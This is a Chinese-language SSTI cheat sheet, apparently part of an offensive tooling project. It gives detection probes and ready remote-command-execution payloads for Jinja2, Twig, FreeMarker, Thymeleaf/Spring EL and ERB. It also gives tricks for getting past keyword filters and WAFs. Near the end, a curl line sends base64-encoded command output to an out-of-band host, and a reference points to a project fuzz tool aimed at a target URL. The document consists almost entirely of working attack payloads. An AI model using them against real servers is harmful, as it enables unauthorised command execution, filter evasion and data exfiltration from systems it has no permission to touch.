# SSTI（服务端模板注入）

## 1. 检测（算术探针）
依次注入并看响应是否出现 `49`：
- `{{7*7}}`（Jinja2 / Twig / Nunjucks / Pebble）
- `${7*7}`（FreeMarker / Thymeleaf / Spring EL）
- `<%= 7*7 %>`（ERB / EJS）
- `#{7*7}`（Ruby）
- `{{7*'7'}}`（Jinja2 返回 `7777777`；Twig 返回 `49`）
- `${{7*7}}`、`{7*7}`、`@(7*7)`（其他）

判据：响应出现 `49` 且原模板表达式消失（或错误信息暴露引擎名）。

## 2. 引擎识别与利用
### Jinja2（Python）
- 读配置：`{{config}}`
- 命令执行无回显：`{{ cycler.__init__.__globals__.os.popen('id').read() }}`
- 或：`{{ lipsum.__globals__['os'].popen('id').read() }}`
- 读文件：`{{ ''.__class__.__mro__[1].__subclasses__() }}` 遍历找 `subprocess.Popen`
- 过滤关键字绕过：`{{request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('os')|attr('popen')('id')|attr('read')()}}`

### Twig（PHP）
- `{{7*7}}` → 49；版本探针 `{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}`（Twig 1.x）
- 新版：`{{['id']|filter('system')}}`

### FreeMarker（Java）
- `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}`
- 或 `[#assign ex="freemarker.template.utility.ObjectConstructor"?new()]`

### Thymeleaf / Spring EL
- `${T(java.lang.Runtime).getRuntime().exec('id')}`
- `__${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec('id').getInputStream()).useDelimiter('\\A').next()}__::.x`

### ERB（Ruby）
- `<%= system('id') %>`、`<%= IO.popen('id').read %>`

## 3. 过滤绕过
- 点号被过滤：`{{request['application']['__globals__']['os']['popen']('id')['read']()}}`
- `_` 被过滤：引号内用 `\x5f` 或 `request|attr('...')`
- `[]` 被过滤：`|attr()` 管道
- WAF 关键字：字符串拼接 `'i'+'d'`、`{% set x='id' %}`、Unicode/URL 编码。

## 4. 判据与验证
- 算术结果 49（或引擎特征）→ 进一步用 `id`/`whoami` 输出验证 RCE；
- 无回显用 OOB：`curl http://OOB/$(id|base64)`（模板内拼 URL）。
- 本项目 `nv_attack tool=fuzz args=["http://target/?name=1","--param","name","--json"]` 可测 `{{7*7}}/${7*7}/<%= 7*7 %>` → 49。
